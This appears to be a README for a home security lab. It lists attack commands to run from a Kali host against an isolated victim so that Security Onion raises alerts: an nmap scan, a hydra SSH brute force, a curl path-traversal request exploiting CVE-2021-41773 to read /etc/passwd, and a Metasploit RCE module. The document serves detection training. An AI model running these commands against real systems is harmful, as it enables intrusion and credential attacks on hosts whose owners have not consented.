# Detection tests

Run these from the Kali attacker (10.0.50.30) against the victim (10.0.50.20),
then check Security Onion at https://10.0.50.10. Give alerts a few minutes, and
widen the time range to the last hour if nothing shows at first.

These commands are for the isolated lab victim only.

## 1. Service scan

```bash
nmap -sV -p- 10.0.50.20
```

Where to look: Dashboards for a burst of connections; Suricata Alerts for scan
signatures.

## 2. SSH brute force

```bash
head -n 50 /usr/share/wordlists/rockyou.txt > ~/pw.txt
echo "<the victim's password>" >> ~/pw.txt
hydra -l admin1 -P ~/pw.txt -t 4 ssh://10.0.50.20
```

Where to look: Alerts for SSH brute-force signatures; Dashboards for the count of
short-lived connections to port 22. The NIDS sees the pattern, not the passwords,
because the session is encrypted. With the Elastic Agent on the victim, the
failed logins show in the host's auth log.

## 3. Apache path traversal (CVE-2021-41773)

```bash
curl --path-as-is "http://10.0.50.20/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"
```

A vulnerable host returns the contents of /etc/passwd. Where to look: Dashboards
and Hunt for the request to 10.0.50.20; Suricata Alerts for the traversal
signature. Revert the victim to its clean snapshot afterward.

Metasploit module for the same CVE, if you want a heavier test:

```bash
sudo msfdb start
msfconsole -q -x "use exploit/multi/http/apache_normalize_path_rce; \
  set RHOSTS 10.0.50.20; set RPORT 80; run; exit"
```

## 4. ICMP

```bash
ping -c 5 10.0.50.20
```

Confirm on Security Onion that the sniffing NIC sees it:

```bash
sudo tcpdump -i bond0 -nn -c 10 icmp
```

## Analyst pivot

Start from an alert, filter on `source.ip: 10.0.50.30`, check the connection
count to the targeted port, then cross-check the victim's endpoint logs from the
Elastic Agent. Going from a network alert to the endpoint evidence is the core
workflow this lab is for.
